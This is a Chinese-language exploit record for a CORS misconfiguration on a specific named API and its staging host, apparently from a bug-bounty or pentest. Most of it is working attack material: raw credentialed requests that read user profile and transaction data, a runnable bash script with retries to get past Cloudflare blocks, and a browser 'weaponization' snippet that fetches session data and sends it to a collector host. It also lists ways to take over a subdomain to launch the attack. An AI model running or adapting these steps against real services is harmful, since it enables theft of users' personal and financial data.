# CORS 反射任意 Origin + Allow-Credentials:true —— 实测记录与复现脚本
# 目标族：api.<主域> / staging.api.<主域>（Node+Express，Cloudflare 前置）
# 结果：medium（第三方源被 SameSite=Strict 拦，同站子域来源可直接读会话数据）

## 0. 环境与前置
# - curl 8.x，--http1.1（HTTP/2 下 CF 更容易 403）
# - 一个自注册低权账号（本次为测试号 user@example.com / <REDACTED>，uid 6af42d9a91bd8e3193b60bb2）
# - 登录必须用 application/x-www-form-urlencoded 或 HTTP/2 + 浏览器头；
#   JSON body + HTTP/1.1 会被 Cloudflare WAF 403 "Sorry, you have been blocked"
# - CF 对脚本请求间歇 403：每次新建连接重试至非 403

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36'

## 1. 预检：任意源放行 + 允许 authorization 头 + 允许凭据
# request
OPTIONS /v2/auth/me HTTP/1.1
Host: api.usenosh.com
Origin: https://evil.example
Access-Control-Request-Method: GET
Access-Control-Request-Headers: authorization,content-type

# response（HTTP/1.1 204 No Content）
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
Access-Control-Allow-Methods: GET,HEAD,PUT,PATCH,POST,DELETE
Access-Control-Allow-Headers: authorization,content-type

## 2. 登录取会话（同时是 SameSite 判据来源）
# request
POST /v2/auth/login HTTP/2
Host: api.usenosh.com
Content-Type: application/json
Origin: https://web.usenosh.com

{"email":"user@example.com","password":"<REDACTED>"}

# response（HTTP/2 200）
set-cookie: accessToken=eyJ…; Domain=usenosh.com; Path=/; HttpOnly; Secure; SameSite=Strict
set-cookie: refreshToken=eyJ…; Domain=usenosh.com; Path=/; HttpOnly; Secure; SameSite=Strict
access-control-allow-origin: https://web.usenosh.com
access-control-allow-credentials: true

# 结论：SameSite=Strict 是「静态反射 → 浏览器可利用」之间唯一的屏障；
#       第三方源(evil.example)不携带 Cookie，同站子域(evil.usenosh.com)携带。

## 3. 带会话读 /v2/auth/me —— 反射 + ACAC + 完整用户数据
GET /v2/auth/me HTTP/1.1
Host: api.usenosh.com
Origin: https://evil.example
Cookie: accessToken=<上一步 accessToken>

# response HTTP/1.1 200 OK, Content-Length: 1362
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
{"message":"data fetched","success":true,"user":{"_id":"6af42d9a91bd8e3193b60bb2",
 "email":"user@example.com","phoneNumber":"2348099999999","name":"<REDACTED>",
 "role":"user","wallets":…}}

## 4. 同站子域来源读取资金流水（这是真实可利用路径下的可读数据）
GET /v2/transactions/user/6af42d9a91bd8e3193b60bb2?limit=5 HTTP/1.1
Host: api.usenosh.com
Origin: https://evil.usenosh.com
Cookie: accessToken=<同上>

# response HTTP/1.1 200 OK, Content-Length: 5370
Access-Control-Allow-Origin: https://evil.usenosh.com
Access-Control-Allow-Credentials: true
{"transactions":[{"user":{"phoneNumber":"2348099999999","name":"<REDACTED>"},
 "amount":14200,"status":"rejected","docId":…}]}

## 5. Origin: null 也被反射（sandbox iframe / data: 文档）
GET /v2/settings HTTP/1.1
Host: api.usenosh.com
Origin: null
# → HTTP/1.1 200, Access-Control-Allow-Origin: null, Access-Control-Allow-Credentials: true

## 6. 变体矩阵与阴性对照（一次性跑完）
# 反射：https://evil.example / https://evil.usenosh.com / https://usenosh.com.evil.example / null
# 阴性对照 1：不带 Origin        → 无 ACAO，仅 Access-Control-Allow-Credentials: true + Vary: Origin
# 阴性对照 2：不带 Cookie/Token  → 401，但仍回 ACAO + ACAC（服务端不校验 Origin 与凭据的绑定）
# 附加：Authorization: Bearer <accessToken> + Origin: https://evil.example → 200 且回 ACAO
#       → 两种凭据通道（Cookie / Bearer）均不做 Origin 校验

## 7. staging 同族实例复验
# GET https://staging.api.usenosh.com/v2/settings  Origin: https://evil.example
#   → 200 + ACAO 反射 + ACAC: true
# OPTIONS https://staging.api.usenosh.com/v2/auth/login
#   → 204 放行 authorization,content-type

## 8. 复现脚本（可直接跑）
#!/usr/bin/env bash
set -u
API="${1:-https://api.usenosh.com}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36'
TOK="${TOK:-}"   # 可选：Bearer 或 Cookie accessToken 值

req() {  # 重试到非 403，规避 Cloudflare 间歇拦截
  for i in 1 2 3 4 5 6 7 8; do
    out=$(curl -sS -i --http1.1 --connect-timeout 10 -m 20 "$@")
    code=$(printf '%s' "$out" | head -1 | awk '{print $2}')
    [ "$code" = "403" ] && continue
    printf '%s\n' "$out"; return 0
  done
  echo "!! 连续 403（Cloudflare），换出口 IP 或换时间重试" >&2; return 1
}

echo "== [1] 预检定性 (Origin: https://evil.example)"
req -X OPTIONS "$API/v2/auth/me" \
  -H "User-Agent: $UA" -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: GET' \
  -H 'Access-Control-Request-Headers: authorization,content-type' \
  | grep -iE '^HTTP/|access-control-'

echo "== [2] 反射矩阵"
for o in https://evil.example https://evil.usenosh.com https://usenosh.com.evil.example null; do
  echo "-- Origin: $o"
  req "$API/v2/settings" -H "User-Agent: $UA" -H "Origin: $o" \
    | grep -iE '^HTTP/|access-control-'
done

echo "== [3] 阴性对照：不带 Origin"
req "$API/v2/settings" -H "User-Agent: $UA" | grep -iE '^HTTP/|access-control-'

if [ -n "$TOK" ]; then
  echo "== [4] 带凭据读 /v2/auth/me（判据：200 + ACAO 反射 + ACAC + 用户字段）"
  req "$API/v2/auth/me" -H "User-Agent: $UA" -H 'Origin: https://evil.example' \
    -H "Cookie: accessToken=$TOK" -H "Authorization: Bearer $TOK"
fi

## 9. 浏览器侧武器化骨架（同站子域跳板成立时）
# 托管在 https://<可控的 *.主域 子域>/x.html：
#   fetch('https://api.主域/v2/auth/me', {credentials:'include'})
#     .then(r=>r.json()).then(d=>new Image().src='https://<收集端>/?d='+encodeURIComponent(JSON.stringify(d)))
# 必要条件：① ACAO 反射该子域 ② ACAC:true ③ Cookie 为同站（Domain=主域、SameSite=Strict 也可）
# 子域来源清单（recon 阶段建立）：悬空 CNAME 未接管、WordPress 子站可发文/可注入 HTML、
# 可上传 HTML 的静态桶、被收购/弃用的旧业务子域。

## 10. 判据汇总
# 成立：OPTIONS 204 + ACAO=请求 Origin + ACAC:true + 全方法放行（无白名单）
# 可利用：SameSite=None 或缺失（第三方源可读）→ high/critical
#         SameSite=Strict/Lax 且存在可控 *.主域 子域 → medium（本条）
#         Strict 且子域全集不可控 → low（仅为配置缺陷 + 未来风险）
# 失败：403 CF 页、非 JSON 响应、只有 ACAO 无 ACAC、只有预检回显但实际 GET 不回显